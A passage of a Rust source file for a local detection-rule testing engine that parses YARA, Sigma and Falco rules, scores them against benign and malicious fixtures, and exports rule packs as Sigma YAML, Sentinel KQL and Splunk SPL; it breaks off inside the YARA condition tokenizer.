//! Real Local Detection-as-Code Runner & Query Exporter (`W17`).
//!
//! Pure Rust, bounded, deterministic local verification engine for:
//! - **YARA** rules (`strings` text/hex patterns with `nocase`/`ascii`/`wide` modifiers and boolean
//!   `condition` expressions evaluated against raw text or hex-encoded binary fixtures).
//! - **Sigma** YAML rules (`logsource`, `detection` selections/filters with `|contains`,
//!   `|startswith`, `|endswith`, `|all`, `|cased` modifiers and boolean `condition` expressions
//!   evaluated against structured JSON log fixtures).
//! - **Falco** YAML rules (`proc.name`, `evt.type`, `fd.name`, `container.id`, etc. with `=`,
//!   `!=`, `contains`, `icontains`, `startswith`, `endswith`, `in (...)`, `exists`, and boolean
//!   `and`/`or`/`not` expressions evaluated against structured syscall/container JSON fixtures).
//! - **Detection Rule Pack Export**: emits Git-ready Sigma YAML, Microsoft Sentinel KQL, and
//!   Splunk SPL with strict escaping to prevent YAML, KQL, and SPL injection.

use std::collections::{BTreeMap, BTreeSet};

use serde::{Deserialize, Serialize};
use serde_json::Value as JsonValue;
use serde_yaml_ng::Value as YamlValue;
use thiserror::Error;

/// Maximum detection rule source size in bytes (`256 KiB`).
pub const MAX_DETECTION_RULE_BYTES: usize = 256 * 1024;

/// Maximum single fixture payload size in bytes (`512 KiB`).
pub const MAX_DETECTION_FIXTURE_BYTES: usize = 512 * 1024;

/// Maximum test cases evaluated per suite invocation.
pub const MAX_DETECTION_CASES: usize = 1_000;

/// Maximum nested parenthesis/expression recursion depth in rule conditions.
pub const MAX_CONDITION_DEPTH: usize = 32;

/// Maximum condition tokens accepted per rule.
pub const MAX_CONDITION_TOKENS: usize = 2_048;

/// Maximum string patterns accepted in a single YARA rule.
pub const MAX_YARA_STRINGS: usize = 256;

/// Maximum expanded items allowed inside a single Falco `in (...)` predicate.
pub const MAX_FALCO_IN_ITEMS: usize = 4_096;

/// Errors emitted while parsing, validating, evaluating, or exporting detection rules.
#[derive(Debug, Clone, PartialEq, Eq, Error)]
pub enum DetectionError {
    #[error("detection rule source is empty")]
    EmptyRule,
    #[error("detection rule exceeds maximum byte size ({size} > {max})")]
    RuleTooLarge { size: usize, max: usize },
    #[error("too many test cases ({count} > {max})")]
    TooManyCases { count: usize, max: usize },
    #[error("test case '{case_id}' payload exceeds maximum byte size ({size} > {max})")]
    FixtureTooLarge {
        case_id: String,
        size: usize,
        max: usize,
    },
    #[error("invalid YARA rule: {0}")]
    InvalidYara(String),
    #[error("invalid Sigma YAML rule: {0}")]
    InvalidSigma(String),
    #[error("invalid Falco YAML rule: {0}")]
    InvalidFalco(String),
    #[error("invalid fixture payload in case '{case_id}': {reason}")]
    InvalidFixture { case_id: String, reason: String },
    #[error("condition expression error: {0}")]
    InvalidCondition(String),
    #[error("YAML serialization error: {0}")]
    YamlSerialize(String),
}

/// Supported local detection-as-code rule languages.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DetectionRuleKind {
    Yara,
    Sigma,
    Falco,
}

/// Input detection rule source and language tag.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DetectionRuleInput {
    pub kind: DetectionRuleKind,
    pub source: String,
}

/// Single positive or benign baseline test fixture for a detection rule.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DetectionTestCase {
    pub id: String,
    #[serde(default)]
    pub description: String,
    /// `true` when the fixture represents malicious activity that must trigger the rule;
    /// `false` when the fixture represents benign baseline telemetry that must not trigger.
    pub expected_match: bool,
    /// Text payload (YARA) or structured JSON object string (Sigma / Falco).
    #[serde(default)]
    pub payload: String,
    /// Optional hex-encoded binary bytes for YARA fixtures (takes precedence over `payload`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub payload_hex: Option<String>,
}

/// Per-case evaluation detail recorded in [`DetectionTestReport`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DetectionCaseResult {
    pub case_id: String,
    pub expected_match: bool,
    pub actual_match: bool,
    pub correct: bool,
    pub matched_indicators: Vec<String>,
}

/// Which kind of case a suite lacks to show anything about its rule.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum MissingCases {
    /// No case the rule should match, so nothing shows it can fire.
    Match,
    /// No case the rule should not match, so nothing shows it can stay quiet.
    Benign,
    Both,
}

/// What a suite says about its rule.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RuleOutcome {
    /// It caught a case it should catch, stayed quiet on one it should not, and got none wrong.
    Passed,
    /// It got a case wrong.
    Failed,
    /// It got no case wrong, but a kind of case was not there to be got wrong.
    NotProven(MissingCases),
}

/// Confusion-matrix and outcome report returned by [`run_detection_test_suite`].
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct DetectionTestReport {
    pub rule_name: String,
    pub kind: DetectionRuleKind,
    pub total_cases: usize,
    pub expected_positives: usize,
    pub expected_negatives: usize,
    pub tp: usize,
    pub fp: usize,
    pub tn: usize,
    pub fn_count: usize,
    /// `None` when the rule matched nothing.
    pub precision: Option<f64>,
    /// `None` when no match was expected.
    pub recall: Option<f64>,
    pub outcome: RuleOutcome,
    pub case_results: Vec<DetectionCaseResult>,
}

/// Git-ready detection rule export pack across Sigma YAML, Sentinel KQL, and Splunk SPL.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DetectionRulePack {
    pub rule_id: String,
    pub rule_name: String,
    pub source_kind: DetectionRuleKind,
    pub sigma_yaml: String,
    pub kql_query: String,
    pub spl_query: String,
}

// ============================================================================
// Public Entrypoints
// ============================================================================

/// Evaluate a YARA, Sigma, or Falco detection rule deterministically against positive and benign
/// test fixtures, computing precision, recall, confusion counts, and the outcome.
pub fn run_detection_test_suite(
    rule: &DetectionRuleInput,
    cases: &[DetectionTestCase],
) -> Result<DetectionTestReport, DetectionError> {
    validate_rule_bounds(&rule.source)?;
    if cases.len() > MAX_DETECTION_CASES {
        return Err(DetectionError::TooManyCases {
            count: cases.len(),
            max: MAX_DETECTION_CASES,
        });
    }

    let compiled = compile_rule(rule)?;
    compiled.as_its_tool_reads_it()?;
    let rule_name = compiled.name().to_string();

    let mut tp = 0usize;
    let mut fp = 0usize;
    let mut tn = 0usize;
    let mut fn_count = 0usize;
    let mut expected_positives = 0usize;
    let mut expected_negatives = 0usize;
    let mut case_results = Vec::with_capacity(cases.len());

    for case in cases {
        let payload_len = case
            .payload_hex
            .as_ref()
            .map_or(case.payload.len(), String::len);
        if payload_len > MAX_DETECTION_FIXTURE_BYTES {
            return Err(DetectionError::FixtureTooLarge {
                case_id: case.id.clone(),
                size: payload_len,
                max: MAX_DETECTION_FIXTURE_BYTES,
            });
        }

        let (actual_match, matched_indicators) = compiled.evaluate_case(case)?;
        if case.expected_match {
            expected_positives += 1;
            if actual_match {
                tp += 1;
            } else {
                fn_count += 1;
            }
        } else {
            expected_negatives += 1;
            if actual_match {
                fp += 1;
            } else {
                tn += 1;
            }
        }

        case_results.push(DetectionCaseResult {
            case_id: case.id.clone(),
            expected_match: case.expected_match,
            actual_match,
            correct: actual_match == case.expected_match,
            matched_indicators,
        });
    }

    let share = |part: usize, whole: usize| (whole > 0).then(|| part as f64 / whole as f64);
    let precision = share(tp, tp + fp);
    let recall = share(tp, expected_positives);
    let outcome = if fp + fn_count > 0 {
        RuleOutcome::Failed
    } else {
        match (expected_positives, expected_negatives) {
            (0, 0) => RuleOutcome::NotProven(MissingCases::Both),
            (0, _) => RuleOutcome::NotProven(MissingCases::Match),
            (_, 0) => RuleOutcome::NotProven(MissingCases::Benign),
            _ => RuleOutcome::Passed,
        }
    };

    Ok(DetectionTestReport {
        rule_name,
        kind: rule.kind,
        total_cases: cases.len(),
        expected_positives,
        expected_negatives,
        tp,
        fp,
        tn,
        fn_count,
        precision,
        recall,
        outcome,
        case_results,
    })
}

/// Export a detection rule (YARA, Sigma, or Falco) into a Git-ready pack containing strictly
/// escaped Sigma YAML, Microsoft Sentinel KQL, and Splunk SPL queries.
pub fn export_detection_rule_pack(
    rule: &DetectionRuleInput,
) -> Result<DetectionRulePack, DetectionError> {
    validate_rule_bounds(&rule.source)?;
    let compiled = compile_rule(rule)?;
    compiled.as_its_tool_reads_it()?;

    match compiled {
        CompiledRule::Sigma(sigma) => export_from_sigma(&sigma),
        CompiledRule::Yara(yara) => export_from_yara(&yara),
        CompiledRule::Falco(falco) => export_from_falco(&falco),
    }
}

/// The name of the one rule a test of `rule` tries, and the ATT&CK techniques that rule names.
/// The text may hold other rules, and none of them is tried.
pub(crate) fn tested_rule(
    rule: &DetectionRuleInput,
) -> Result<(String, Vec<String>), DetectionError> {
    validate_rule_bounds(&rule.source)?;
    let compiled = compile_rule(rule)?;
    let labels = match &compiled {
        CompiledRule::Yara(r) => &r.labels,
        CompiledRule::Falco(r) => &r.labels,
        // Only one document parses as a Sigma rule.
        CompiledRule::Sigma(_) => &rule.source,
    };
    Ok((
        compiled.name().to_string(),
        domain::attack_techniques_in(labels),
    ))
}

fn validate_rule_bounds(source: &str) -> Result<(), DetectionError> {
    if source.trim().is_empty() {
        return Err(DetectionError::EmptyRule);
    }
    if source.len() > MAX_DETECTION_RULE_BYTES {
        return Err(DetectionError::RuleTooLarge {
            size: source.len(),
            max: MAX_DETECTION_RULE_BYTES,
        });
    }
    Ok(())
}

enum CompiledRule {
    Yara(YaraRule),
    Sigma(SigmaRule),
    Falco(FalcoRule),
}

impl CompiledRule {
    fn name(&self) -> &str {
        match self {
            Self::Yara(r) => &r.name,
            Self::Sigma(r) => &r.title,
            Self::Falco(r) => &r.name,
        }
    }

    /// Refuses a rule that is readable, but that its own tool would run as another one.
    fn as_its_tool_reads_it(&self) -> Result<(), DetectionError> {
        match self {
            Self::Yara(YaraRule {
                refused: Some(why), ..
            }) => Err(DetectionError::InvalidYara(why.clone())),
            Self::Falco(FalcoRule {
                refused: Some(why), ..
            }) => Err(DetectionError::InvalidFalco(why.clone())),
            _ => Ok(()),
        }
    }

    fn evaluate_case(
        &self,
        case: &DetectionTestCase,
    ) -> Result<(bool, Vec<String>), DetectionError> {
        match self {
            Self::Yara(r) => {
                let bytes = if let Some(hex_str) = &case.payload_hex {
                    let clean: String = hex_str
                        .chars()
                        .filter(|c| !c.is_ascii_whitespace())
                        .collect();
                    hex::decode(&clean).map_err(|e| DetectionError::InvalidFixture {
                        case_id: case.id.clone(),
                        reason: format!("invalid hex payload: {e}"),
                    })?
                } else {
                    case.payload.as_bytes().to_vec()
                };
                Ok(r.evaluate(&bytes))
            }
            Self::Sigma(r) => {
                let val: JsonValue = serde_json::from_str(&case.payload).map_err(|e| {
                    DetectionError::InvalidFixture {
                        case_id: case.id.clone(),
                        reason: format!("invalid JSON log fixture: {e}"),
                    }
                })?;
                if !val.is_object() {
                    return Err(DetectionError::InvalidFixture {
                        case_id: case.id.clone(),
                        reason: "Sigma fixture must be a JSON object".to_string(),
                    });
                }
                Ok(r.evaluate(&val))
            }
            Self::Falco(r) => {
                let val: JsonValue = serde_json::from_str(&case.payload).map_err(|e| {
                    DetectionError::InvalidFixture {
                        case_id: case.id.clone(),
                        reason: format!("invalid JSON syscall fixture: {e}"),
                    }
                })?;
                if !val.is_object() {
                    return Err(DetectionError::InvalidFixture {
                        case_id: case.id.clone(),
                        reason: "Falco fixture must be a JSON object".to_string(),
                    });
                }
                Ok(r.evaluate(&val))
            }
        }
    }
}

fn compile_rule(rule: &DetectionRuleInput) -> Result<CompiledRule, DetectionError> {
    match rule.kind {
        DetectionRuleKind::Yara => Ok(CompiledRule::Yara(parse_yara_rule(&rule.source)?)),
        DetectionRuleKind::Sigma => Ok(CompiledRule::Sigma(parse_sigma_rule(&rule.source)?)),
        DetectionRuleKind::Falco => Ok(CompiledRule::Falco(parse_falco_rule(&rule.source)?)),
    }
}

// ============================================================================
// 1. YARA Parser & Deterministic Evaluator
// ============================================================================

#[derive(Debug, Clone)]
enum YaraPattern {
    Text {
        bytes: Vec<u8>,
        nocase: bool,
        ascii: bool,
        wide: bool,
    },
    Hex(Vec<Option<u8>>),
}

#[derive(Debug, Clone)]
enum YaraCondExpr {
    AllOfThem,
    AnyOfThem,
    NoneOfThem,
    CountOfThem(usize),
    AllOfPrefix(String),
    AnyOfPrefix(String),
    Var(String),
    Not(Box<YaraCondExpr>),
    And(Box<YaraCondExpr>, Box<YaraCondExpr>),
    Or(Box<YaraCondExpr>, Box<YaraCondExpr>),
}

#[derive(Debug, Clone)]
struct YaraRule {
    name: String,
    /// Its name, tags and meta section, where it may name what it is for.
    labels: String,
    description: Option<String>,
    strings: BTreeMap<String, YaraPattern>,
    condition: YaraCondExpr,
    /// Why YARA would report no match of it, so that nothing is run with it.
    refused: Option<String>,
}

impl YaraRule {
    fn evaluate(&self, haystack: &[u8]) -> (bool, Vec<String>) {
        let mut matched = BTreeSet::new();
        for (ident, pattern) in &self.strings {
            if pattern_matches(pattern, haystack) {
                matched.insert(ident.clone());
            }
        }
        let result = eval_yara_cond(&self.condition, &self.strings, &matched);
        (result, matched.into_iter().collect())
    }
}

fn pattern_matches(pattern: &YaraPattern, haystack: &[u8]) -> bool {
    match pattern {
        YaraPattern::Text {
            bytes,
            nocase,
            ascii,
            wide,
        } => {
            if bytes.is_empty() {
                return false;
            }
            let check_ascii = *ascii || !*wide;
            let ascii_hit = check_ascii && find_subslice(haystack, bytes, *nocase);
            if ascii_hit {
                return true;
            }
            if *wide {
                let mut wide_bytes = Vec::with_capacity(bytes.len() * 2);
                for &b in bytes {
                    wide_bytes.push(b);
                    wide_bytes.push(0x00);
                }
                return find_subslice(haystack, &wide_bytes, *nocase);
            }
            false
        }
        YaraPattern::Hex(pat) => {
            if pat.is_empty() || pat.len() > haystack.len() {
                return false;
            }
            haystack.windows(pat.len()).any(|win| {
                win.iter()
                    .zip(pat.iter())
                    .all(|(h, p)| p.is_none_or(|b| *h == b))
            })
        }
    }
}

fn find_subslice(haystack: &[u8], needle: &[u8], nocase: bool) -> bool {
    if needle.is_empty() || needle.len() > haystack.len() {
        return false;
    }
    if !nocase {
        return haystack.windows(needle.len()).any(|w| w == needle);
    }
    haystack.windows(needle.len()).any(|w| {
        w.iter()
            .zip(needle.iter())
            .all(|(a, b)| a.eq_ignore_ascii_case(b))
    })
}

fn eval_yara_cond(
    expr: &YaraCondExpr,
    all_strings: &BTreeMap<String, YaraPattern>,
    matched: &BTreeSet<String>,
) -> bool {
    match expr {
        YaraCondExpr::AllOfThem => !all_strings.is_empty() && matched.len() == all_strings.len(),
        YaraCondExpr::AnyOfThem => !matched.is_empty(),
        YaraCondExpr::NoneOfThem => matched.is_empty(),
        YaraCondExpr::CountOfThem(n) => matched.len() >= *n,
        YaraCondExpr::AllOfPrefix(prefix) => {
            let matching_defs: Vec<&String> = all_strings
                .keys()
                .filter(|k| k.starts_with(prefix.as_str()))
                .collect();
            !matching_defs.is_empty() && matching_defs.iter().all(|k| matched.contains(*k))
        }
        YaraCondExpr::AnyOfPrefix(prefix) => matched.iter().any(|k| k.starts_with(prefix.as_str())),
        YaraCondExpr::Var(name) => matched.contains(name),
        YaraCondExpr::Not(inner) => !eval_yara_cond(inner, all_strings, matched),
        YaraCondExpr::And(lhs, rhs) => {
            eval_yara_cond(lhs, all_strings, matched) && eval_yara_cond(rhs, all_strings, matched)
        }
        YaraCondExpr::Or(lhs, rhs) => {
            eval_yara_cond(lhs, all_strings, matched) || eval_yara_cond(rhs, all_strings, matched)
        }
    }
}

fn strip_yara_comments(source: &str) -> String {
    let bytes = source.as_bytes();
    let mut out = String::with_capacity(source.len());
    let mut i = 0usize;
    let mut in_quote = false;
    let mut escaped = false;

    while i < bytes.len() {
        if in_quote {
            let ch = source[i..].chars().next().unwrap_or('\0');
            out.push(ch);
            if escaped {
                escaped = false;
            } else if ch == '\\' {
                escaped = true;
            } else if ch == '"' {
                in_quote = false;
            }
            i += ch.len_utf8();
            continue;
        }

        if bytes[i] == b'"' {
            in_quote = true;
            out.push('"');
            i += 1;
            continue;
        }
        if bytes[i] == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            continue;
        }
        if bytes[i] == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            i += 2;
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                if bytes[i] == b'\n' {
                    out.push('\n');
                }
                i += 1;
            }
            if i + 1 < bytes.len() {
                i += 2;
            } else {
                if i < bytes.len() && bytes[i] == b'\n' {
                    out.push('\n');
                }
                i = bytes.len();
            }
            continue;
        }
        let ch = source[i..].chars().next().unwrap_or('\0');
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn parse_yara_rule(source: &str) -> Result<YaraRule, DetectionError> {
    let cleaned = strip_yara_comments(source);
    let trimmed = cleaned.trim();
    let rule_idx = trimmed
        .find("rule")
        .ok_or_else(|| DetectionError::InvalidYara("missing `rule <name>` header".to_string()))?;
    let refused = trimmed[..rule_idx]
        .split_whitespace()
        .find(|word| matches!(*word, "private" | "global"))
        .map(|kind| {
            format!("a {kind} rule reports no match of its own, so a test of it shows nothing")
        });
    let after_rule = trimmed[rule_idx + 4..].trim_start();
    let brace_open = after_rule
        .find('{')
        .ok_or_else(|| DetectionError::InvalidYara("missing opening `{`".to_string()))?;
    let header_part = after_rule[..brace_open].trim();
    let name = header_part
        .split(|c: char| c.is_ascii_whitespace() || c == ':')
        .next()
        .unwrap_or("")
        .trim()
        .to_string();
    if name.is_empty() || !name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') {
        return Err(DetectionError::InvalidYara(format!(
            "invalid rule name '{name}'"
        )));
    }

    let body_with_close = &after_rule[brace_open + 1..];
    let brace_close = body_with_close
        .rfind('}')
        .ok_or_else(|| DetectionError::InvalidYara("missing closing `}`".to_string()))?;
    let body = &body_with_close[..brace_close];

    // Partition body into meta / strings / condition sections by keyword headers
    let (meta_sec, strings_sec, cond_sec) = split_yara_sections(body)?;

    let description = meta_sec.as_deref().and_then(extract_yara_meta_description);
    let strings = if let Some(sec) = strings_sec {
        parse_yara_strings(&sec)?
    } else {
        BTreeMap::new()
    };
    let cond_str = cond_sec
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .ok_or_else(|| DetectionError::InvalidYara("missing `condition:` section".to_string()))?;

    let condition = parse_yara_condition(&cond_str, &strings)?;

    let labels = format!("{header_part}\n{}", meta_sec.as_deref().unwrap_or(""));
    Ok(YaraRule {
        name,
        labels,
        description,
        strings,
        condition,
        refused,
    })
}

type YaraSections = (Option<String>, Option<String>, Option<String>);

fn split_yara_sections(body: &str) -> Result<YaraSections, DetectionError> {
    #[derive(Clone, Copy, PartialEq, Eq)]
    enum Sec {
        Meta,
        Strings,
        Condition,
    }

    let bytes = body.as_bytes();
    let mut markers: Vec<(Sec, usize, usize)> = Vec::new();
    let mut i = 0usize;
    let mut in_quote = false;
    let mut escaped = false;
    let mut brace_depth = 0usize;

    while i < bytes.len() {
        let b = bytes[i];
        if in_quote {
            if escaped {
                escaped = false;
            } else if b == b'\\' {
                escaped = true;
            } else if b == b'"' {
                in_quote = false;
            }
            i += 1;
            continue;
        }
        if b == b'"' {
            in_quote = true;
            i += 1;
            continue;
        }
        if b == b'{' {
            brace_depth += 1;
            i += 1;
            continue;
        }
        if b == b'}' {
            brace_depth = brace_depth.saturating_sub(1);
            i += 1;
            continue;
        }

        let at_boundary = i == 0 || bytes[i - 1].is_ascii_whitespace();
        if brace_depth == 0 && at_boundary {
            let candidates = [
                ("meta", Sec::Meta),
                ("strings", Sec::Strings),
                ("condition", Sec::Condition),
            ];
            let mut matched_marker = false;
            for (kw, sec) in candidates {
                let kw_bytes = kw.as_bytes();
                if i + kw_bytes.len() < bytes.len() && &bytes[i..i + kw_bytes.len()] == kw_bytes {
                    let mut j = i + kw_bytes.len();
                    while j < bytes.len() && matches!(bytes[j], b' ' | b'\t') {
                        j += 1;
                    }
                    if j < bytes.len() && bytes[j] == b':' {
                        markers.push((sec, i, j + 1));
                        i = j + 1;
                        matched_marker = true;
                        break;
                    }
                }
            }
            if matched_marker {
                continue;
            }
        }
        i += 1;
    }

    if let Some(&(_, first_start, _)) = markers.first()
        && !body[..first_start].trim().is_empty()
    {
        return Err(DetectionError::InvalidYara(format!(
            "unexpected content before section header: '{}'",
            body[..first_start].trim()
        )));
    }

    let mut meta: Option<String> = None;
    let mut strings: Option<String> = None;
    let mut condition: Option<String> = None;

    for (idx, &(sec, _, content_start)) in markers.iter().enumerate() {
        let content_end = markers.get(idx + 1).map_or(body.len(), |m| m.1);
        let slice = body[content_start..content_end].to_string();
        match sec {
            Sec::Meta => meta = Some(slice),
            Sec::Strings => strings = Some(slice),
            Sec::Condition => condition = Some(slice),
        }
    }

    Ok((meta, strings, condition))
}

fn extract_yara_meta_description(meta: &str) -> Option<String> {
    for line in meta.lines() {
        let t = line.trim();
        if let Some((k, v)) = t.split_once('=')
            && k.trim().eq_ignore_ascii_case("description")
        {
            let v = v.trim();
            if v.len() >= 2 && v.starts_with('"') && v.ends_with('"') {
                return Some(v[1..v.len() - 1].to_string());
            }
            return Some(v.to_string());
        }
    }
    None
}

fn parse_yara_strings(section: &str) -> Result<BTreeMap<String, YaraPattern>, DetectionError> {
    let mut map = BTreeMap::new();
    let bytes = section.as_bytes();
    let mut i = 0usize;

    while i < bytes.len() {
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }
        if map.len() >= MAX_YARA_STRINGS {
            return Err(DetectionError::InvalidYara(format!(
                "exceeded maximum YARA string count ({MAX_YARA_STRINGS})"
            )));
        }
        if bytes[i] != b'$' {
            return Err(DetectionError::InvalidYara(format!(
                "expected `$identifier` in YARA strings section near '{}'",
                section
                    .get(i..)
                    .unwrap_or("")
                    .chars()
                    .take(24)
                    .collect::<String>()
            )));
        }
        let id_start = i;
        i += 1;
        while i < bytes.len() && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_') {
            i += 1;
        }
        let ident = &section[id_start..i];
        if ident.len() < 2 {
            return Err(DetectionError::InvalidYara(format!(
                "invalid YARA string identifier '{ident}'"
            )));
        }
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() || bytes[i] != b'=' {
            return Err(DetectionError::InvalidYara(format!(
                "expected `=` after YARA string identifier '{ident}'"
            )));
        }
        i += 1;
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() {
            return Err(DetectionError::InvalidYara(format!(
                "missing pattern value for '{ident}'"
            )));
        }

        let pattern = if bytes[i] == b'"' {
            i += 1;
            let (pat, consumed) = parse_yara_quoted_string(&section[i..])?;
            i += consumed;
            pat
        } else if bytes[i] == b'{' {
            i += 1;
            let close = section[i..].find('}').ok_or_else(|| {
                DetectionError::InvalidYara(format!("unclosed hex string for '{ident}'"))
            })?;
            let hex_body = &section[i..i + close];
            i += close + 1;
            parse_yara_hex_pattern(hex_body)?
        } else {
            return Err(DetectionError::InvalidYara(format!(
                "unsupported YARA string literal for '{ident}'"
            )));
        };

        map.insert(ident.to_string(), pattern);
    }

    Ok(map)
}

fn parse_yara_quoted_string(after_open: &str) -> Result<(YaraPattern, usize), DetectionError> {
    let bytes = after_open.as_bytes();
    let mut decoded = Vec::new();
    let mut i = 0usize;
    let mut closed = false;

    while i < bytes.len() {
        let b = bytes[i];
        if b == b'"' {
            i += 1;
            closed = true;
            break;
        }
        if b == b'\\' {
            i += 1;
            if i >= bytes.len() {
                return Err(DetectionError::InvalidYara(
                    "trailing escape in YARA string".to_string(),
                ));
            }
            match bytes[i] {
                b'n' => {
                    decoded.push(b'\n');
                    i += 1;
                }
                b'r' => {
                    decoded.push(b'\r');
                    i += 1;
                }
                b't' => {
                    decoded.push(b'\t');
                    i += 1;
                }
                b'\\' => {
                    decoded.push(b'\\');
                    i += 1;
                }
                b'"' => {
                    decoded.push(b'"');
                    i += 1;
                }
                b'x' => {
                    if i + 2 >= bytes.len()
                        || !bytes[i + 1].is_ascii_hexdigit()
                        || !bytes[i + 2].is_ascii_hexdigit()
                    {
                        return Err(DetectionError::InvalidYara(
                            "invalid \\xHH escape in YARA string".to_string(),
                        ));
                    }
                    let hex_pair = &after_open[i + 1..i + 3];
                    let val = u8::from_str_radix(hex_pair, 16).map_err(|_| {
                        DetectionError::InvalidYara(format!("invalid hex escape \\x{hex_pair}"))
                    })?;
                    decoded.push(val);
                    i += 3;
                }
                other => {
                    decoded.push(other);
                    i += 1;
                }
            }
        } else {
            decoded.push(b);
            i += 1;
        }
    }

    if !closed {
        return Err(DetectionError::InvalidYara(
            "unterminated YARA quoted string".to_string(),
        ));
    }

    let mut nocase = false;
    let mut ascii = false;
    let mut wide = false;
    loop {
        let mut ws_end = i;
        while ws_end < bytes.len() && bytes[ws_end].is_ascii_whitespace() {
            ws_end += 1;
        }
        if ws_end >= bytes.len() || bytes[ws_end] == b'$' {
            break;
        }
        let tok_start = ws_end;
        let mut tok_end = tok_start;
        while tok_end < bytes.len() && !bytes[tok_end].is_ascii_whitespace() {
            tok_end += 1;
        }
        let tok = &after_open[tok_start..tok_end];
        match tok.to_ascii_lowercase().as_str() {
            "nocase" => nocase = true,
            "ascii" => ascii = true,
            "wide" => wide = true,
            "fullword" => {}
            other => {
                return Err(DetectionError::InvalidYara(format!(
                    "unsupported YARA string modifier '{other}'"
                )));
            }
        }
        i = tok_end;
    }

    Ok((
        YaraPattern::Text {
            bytes: decoded,
            nocase,
            ascii,
            wide,
        },
        i,
    ))
}

fn parse_yara_hex_pattern(body: &str) -> Result<YaraPattern, DetectionError> {
    let mut out = Vec::new();
    for tok in body.split_whitespace() {
        if tok == "??" {
            out.push(None);
            continue;
        }
        if !tok.is_ascii() || !tok.len().is_multiple_of(2) {
            return Err(DetectionError::InvalidYara(format!(
                "invalid hex token '{tok}'"
            )));
        }
        let bytes = tok.as_bytes();
        let mut idx = 0usize;
        while idx < bytes.len() {
            let pair = &tok[idx..idx + 2];
            if pair == "??" {
                out.push(None);
            } else {
                let val = u8::from_str_radix(pair, 16).map_err(|_| {
                    DetectionError::InvalidYara(format!("invalid hex byte '{pair}'"))
                })?;
                out.push(Some(val));
            }
            idx += 2;
        }
    }
    if out.is_empty() {
        return Err(DetectionError::InvalidYara(
            "empty YARA hex pattern".to_string(),
        ));
    }
    Ok(YaraPattern::Hex(out))
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum YaraTok {
    LParen,
    RParen,
    And,
    Or,
    Not,
    AllOfThem,
    AnyOfThem,
    NoneOfThem,
    CountOfThem(usize),
    AllOfPrefix(String),
    AnyOfPrefix(String),
    Var(String),
}

fn tokenize_yara_condition(input: &str) -> Result<Vec<YaraTok>, DetectionError> {
    let mut raw = Vec::new();
    let bytes = input.as_bytes();
    let mut i = 0usize;

    while i < bytes.len() {
        if raw.len() >= MAX_CONDITION_TOKENS {
            return Err(DetectionError::InvalidCondition(format!(
                "condition exceeded {MAX_CONDITION_TOKENS} tokens"
            )));
        }
        let b = bytes[i];
        if b.is_ascii_whitespace() {
            i += 1;
            continue;
        }
        if b == b'(' {
            raw.push("(".to_string());
            i += 1;
            continue;
        }
        if b == b')' {
            raw.push(")".to_string());
            i += 1;
            continue;
        }
        let start = i;
        while i < bytes.len()
            && !bytes[i].is_ascii_whitespace()
            && bytes[i] != b'('
            && bytes[i] != b')'
        {
            i += 1;
        }
        raw.push(input[start..i].to_string());
    }

    let mut tokens = Vec::new();
    let mut idx = 0usize;
    while idx < raw.len() {
        let cur = raw[idx].as_str();
        let lower = cur.to_ascii_lowercase();
        match lower.as_str() {
            "(" => {
                tokens.push(YaraTok::LParen);
                idx += 1;
            }
            ")" => {
                tokens.push(YaraTok::RParen);
                idx += 1;
            }
            "and" => {
                tokens.push(YaraTok::And);
                idx += 1;
            }
            "or" => {
                tokens.push(YaraTok::Or);
                idx += 1;
            }
            "not" => {
                tokens.push(YaraTok::Not);
                idx += 1;
            }
            "all" | "any" | "none" => {
                let Some(next_of) = raw.get(idx + 1) else {
                    return Err(DetectionError::InvalidCondition(format!(
                        "expected `of` after `{cur}`"
                    )));
                };
                if !next_of.eq_ignore_ascii_case("of") {
                    return Err(DetectionError::InvalidCondition(format!(
                        "expected `of` after `{cur}`, found `{next_of}`"
                    )));
                }
                let Some(target) = raw.get(idx + 2) else {
                    return Err(DetectionError::InvalidCondition(
                        "expected target after `of`".to_string(),
                    ));
                };
                if target.eq_ignore_ascii_case("them") {
                    tokens.push(match lower.as_str() {
                        "all" => YaraTok::AllOfThem,
                        "any" => YaraTok::AnyOfThem,
                        _ => YaraTok::NoneOfThem,
                    });
                    idx += 3;
                } else if target == "("
                    && let (Some(pat), Some(close)) = (raw.get(idx + 3), raw.get(idx + 4))
                    && close == ")"
                    && pat.starts_with('$')
                {
                    let prefix = pat.trim_end_matches('*').to_string();
                    tokens.push(if lower == "all" {
                        YaraTok::AllOfPrefix(prefix)
                    } else {
                        YaraTok::AnyOfPrefix(prefix)
                    });
                    idx += 5;
                } else {
                    return Err(DetectionError::InvalidCondition(format!(
                        "unsupported `of` target '{target}'"
                    )));
                }
            }
            _ if cur.starts_with('$') => {
                tokens.push(YaraTok::Var(cur.to_string()));
                idx += 1;
            }
            _ => {
                if let Ok(n) = cur.parse::<usize>()
                    && raw
                        .get(idx + 1)
                        .is_some_and(|w| w.eq_ignore_ascii_case("of"))
                    && raw
                        .get(idx + 2)
